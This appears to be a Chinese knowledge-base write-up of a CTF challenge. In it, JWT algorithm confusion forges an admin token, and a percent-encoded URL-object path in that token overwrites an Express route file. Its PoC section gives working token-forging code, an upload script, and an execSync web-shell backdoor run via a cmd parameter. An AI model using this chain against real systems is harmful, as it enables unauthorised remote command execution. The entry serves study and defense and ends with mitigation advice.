---
id: web-generic-jwt-confusion-admin-home-url-write-route-rce
title: JWT 算法混淆伪造 isAdmin + token 内 home 用 URL 对象编码路径写入，覆盖 Express 路由文件 RCE
type: scenario
domain: web
path: web/generic/jwt
technique: jwt-confusion-admin-token-path-url-object-route-overwrite-rce
aliases:
- HackThisBox JWT 算法混淆
- isAdmin 伪造文件写入
- home URL 对象任意写
- URL 编码绕过 routes 黑名单
- 覆盖 routes/index.js 后门
- JWT 提权任意文件写入 RCE
tags:
- jwt
- algorithm-confusion
- rs256
- hs256
- nodejs
- express
- arbitrary-file-write
- url-object
- filter-bypass
- rce
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V798
  verified_at: '2026-11-15T03:06:38+08:00'
  notes: 已对照原文与全部21张图核对：expressjwt 以 publicKey 为 secret 且 algorithms=[HS256,RS256]、登录 payload {username,isAdmin:false,home}、/api/upload 管理员分支 savePath=req.auth.home 后 fs.writeFileSync、home 传 href/origin/protocol=file:/hostname 空/pathname=/app/%72%6f%75%74%65%73/index.%6a%73 绕过 /\.\.\/|proc|public|routes|\.js|cron|views 黑名单、自签令牌与 shell.js 后门 PoC 均与原文一致；已将‘无需重启’修正为需进程重载/重启生效（Node 模块缓存）；回显步骤原文未展示，PoC 未在本机执行。
---

## 一句话结论

Express/Node 服务用 `expressjwt` 以 RSA 公钥当 secret 且同时允许 HS256/RS256 时，攻击者用公钥作 HMAC 密钥伪造 `isAdmin:true` 的令牌；上传接口的管理员分支直接把令牌中的 `home` 字段当写入路径，把它构造成 `href`/`origin`/`protocol=file:`/`pathname` 的 URL 形对象并用 URL 编码写入 `routes`、`.js` 等关键字，绕过 JSON 字符串黑名单后覆盖被 `require` 的 Express 路由文件，写入 `execSync` 后门取得命令执行（HackThisBox 研究生赛题解）。

## 原理

- **算法混淆**：`app.use(expressjwt({ secret: publicKey, algorithms: ["HS256", "RS256"] }))` 把 RSA 公钥作为验签密钥，且算法白名单同时包含对称 HS256 与非对称 RS256；攻击者把 header 的 `alg` 改为 HS256，用公开的 RSA 公钥 PEM 文本作为 HMAC 密钥自签，服务端就用同一公钥做 HMAC 校验并通过——签名侧私钥 RS256、验签侧公钥 HMAC 的错配是根因。
- **令牌字段进写入路径**：登录签发的 payload 为 `{username, isAdmin:false, home: username}`；`/api/upload` 中非管理员写到 `./public/upload/${home}/`，而管理员分支 `savePath = req.auth.home;` 直接使用令牌可控字段，随后 `fs.writeFileSync(savePath, data)`，形成管理员才可触达的任意文件写入。伪造 `isAdmin:true` 后写入路径完全由攻击者决定。
- **URL 形对象**：Node 的 fs 路径参数允许 URL 对象，内部判断宽松——对象只要 `href` 与 `origin` 为 truthy 且 `protocol === 'file:'`、`hostname` 为空，就交给 `fileURLToPath` 取 `pathname` 作为本地路径。令牌里传 `{href:"c", origin:"c", protocol:"file:", hostname:"", pathname:"/app/%72%6f%75%74%65%73/index.%6a%73"}` 即可，无需字符串 `file:///...`。
- **编码绕过黑名单**：中间件对 body/query/auth/headers 的 `JSON.stringify` 结果做正则黑名单 `/\.\.\/|proc|public|routes|\.js|cron|views/img`。`pathname` 中的 `routes`、`index.js` 分别写成 `%72%6f%75%74%65%73`、`index.%6a%73`，JSON 里不出现明文关键字；而 `fileURLToPath` 在解析时会做百分号解码，最终落盘仍是 `/app/routes/index.js`。过滤器看的是编码前原文，fs 看的是解码后路径，语义差异即绕过点。
- **覆盖路由文件到 RCE**：应用 `require` 了 `routes/index.js` 等路由模块；上传的后门内容（导出带 `execSync(req.query.cmd)` 的 Router）覆盖该文件后，待进程重新加载该模块（重启或热重载）即由后门路由执行任意命令。注意 Node 会缓存已 require 的模块，覆盖磁盘文件本身不会立即影响运行中的模块实例，题解未展示重载方式与命令回显。

## 触发条件

- Node.js/Express 应用使用 `expressjwt`/`jsonwebtoken` 验签，secret 传入公钥且算法白名单混用 HS256 与 RS256（或直接信任 header 中的 alg）。
- RSA 公钥可获取（jwks 接口、源码、前端资源等）。
- 上传/写文件接口把令牌中的字段直接当作写入路径（本案例仅管理员分支可控完整路径），且对关键字的过滤基于 JSON 字符串黑名单，未做 URL 解码后的路径校验。
- 进程对目标文件（应用目录内被 require 的路由文件）有写权限。

## 利用步骤

1. 从源码或接口拿到 RSA 公钥（本例 `./src/config/public.pem`），确认验签算法白名单包含 HS256。
2. 以公钥文本为 HMAC 密钥自签 HS256 令牌，payload 改为 `isAdmin:true`，`home` 传 URL 形对象，`pathname` 用百分号编码隐藏 `routes`、`index.js` 关键字。
3. 用该 Bearer 令牌向 `/api/upload` 上传 multipart 文件，文件内容为后门路由；黑名单正则因编码后的 pathname 不命中，请求放行。
4. 管理分支 `savePath = req.auth.home`，`fs.writeFileSync` 将上传内容解码写入 `/app/routes/index.js`，覆盖原有路由模块。
5. 访问覆盖后的路由并带上命令参数（如 `?cmd=id`），后门 `execSync` 返回命令输出。

## PoC

自签令牌（Node + jsonwebtoken）：

```javascript
const jwt = require("jsonwebtoken");
const fs = require("fs");
const publicKey = fs.readFileSync("./src/config/public.pem");
const token = jwt.sign({
  username: "admin",
  isAdmin: true,
  home: {
    href: "c", origin: "c", protocol: "file:", hostname: "",
    pathname: "/app/%72%6f%75%74%65%73/index.%6a%73"  // 解码后为 /app/routes/index.js
  }
}, publicKey, { algorithm: "HS256" });
console.log(token);
```

上传后门并利用：

```python
import requests
url = "http://target:8082"
headers = {"Authorization": "Bearer <上一步 token>"}
files = {"file": ("shell.js", open("./shell.js", "rb").read())}
print(requests.post(url + "/api/upload", files=files, headers=headers).text)
```

```javascript
// shell.js：覆盖 routes/index.js 的后门路由
const express = require('express');
const execSync = require('child_process').execSync;
const router = express.Router();
router.get('/', function (req, res) {
  res.send(execSync(req.query.cmd).toString());
});
module.exports = router;
```

```text
GET /?cmd=id HTTP/1.1
Host: target:8082
```

## 变体与关联

- 写入路径变体：若接口只允许非管理员分支，可尝试让 `home` 参与 `path.join` 做目录穿越；本案例直接控制管理员分支的完整 `savePath` 更简单。
- 同一 URL 对象技巧可平移到只读场景：`fs.readFileSync` 接收 `file[href]/[protocol]=file:/[pathname]` 读取任意文件。
- 黑名单绕过通用思路：过滤器对编码前字符串匹配、下游组件解码后再使用，中间任何一层解码（URL、Unicode、双重编码）都可能造成关键字消失。
- 关联：[[web-generic-jwt-rs256-hs256-confusion]]（算法混淆原理）、[[web-nodejs-fs-readfilesync-url-object-arbitrary-file-read]]（fs 的 URL 对象判定条件）、[[web-generic-jwt-unverified-signature-payload-tamper]]（同类令牌字段提权）。

## 检测与防御

- 验签算法白名单只允许固定单一算法，密钥类型与算法绑定；禁止把公钥交给 HMAC 使用（Node 升级 jsonwebtoken 9+、PyJWT 2.x 等含防护的实现）。
- 授权判断不信任 token 中的角色字段做服务端敏感操作；`isAdmin` 等权限必须服务端会话/数据库校验。
- 写入路径不得取自请求或令牌字段：服务端生成路径并 `path.resolve` 后校验前缀白名单；对 fs 参数强制 `typeof === 'string'`，拒绝对象/URL。
- 上传内容与落盘位置分离（随机文件名、专门上传目录），路由/代码文件目录禁止写权限。
- 黑名单过滤必须在完整解码、规范化后再匹配（或直接白名单）；监控应用目录代码文件变更、异常 multipart 上传与带 `cmd` 参数的请求。
